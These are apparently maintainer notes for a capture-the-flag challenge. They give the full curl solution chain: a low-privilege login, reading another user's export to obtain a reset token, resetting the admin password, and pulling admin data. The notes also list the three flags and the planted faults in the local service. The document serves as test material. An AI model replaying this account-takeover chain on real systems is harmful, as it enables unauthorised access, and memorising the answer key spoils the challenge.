# Maintainer notes

## Solution

``` bash
L=$(curl -s -X POST -H 'Content-Type: application/json' -d '{"name":"lena","password":"tea-garden-2026"}' http://127.0.0.1:8080/login | sed 's/.*"token":"\([^"]*\)".*/\1/')
curl -s -H "Authorization: Bearer $L" http://127.0.0.1:8080/users/2/export
```

Then, with the reset token from that answer as `RT`:

``` bash
curl -s -X POST -H 'Content-Type: application/json' -d "{\"token\":\"$RT\",\"password\":\"new-admin-2027\"}" http://127.0.0.1:8080/password/reset
A=$(curl -s -X POST -H 'Content-Type: application/json' -d '{"name":"admin","password":"new-admin-2027"}' http://127.0.0.1:8080/login | sed 's/.*"token":"\([^"]*\)".*/\1/')
curl -s -H "Authorization: Bearer $A" http://127.0.0.1:8080/admin/report
curl -s -H "Authorization: Bearer $A" http://127.0.0.1:8080/admin/audit
```

-   `export-note`: `HACKIN{aa91fe240b2f3fdf972fc7a437e691ea}` in the administrator's export.
-   `admin-report`: `HACKIN{b62d5e71df98f983e332c9c7c0a05a05}` in the board report.
-   `admin-audit`: `HACKIN{98c3427f53c9358d275879d47c4a205a}` in the audit.

## Security note

The names, passwords, and tags are made up. The three faults are the export that
shows a reset token, the reset that accepts any token, and the lack of a check on
the reset's owner. The service listens on 127.0.0.1 in the container, with a
read-only root filesystem, no capabilities, and no network route. The defensive
partner `advanced-nodejs-distrustful-service-001` covers the repair of each fault.
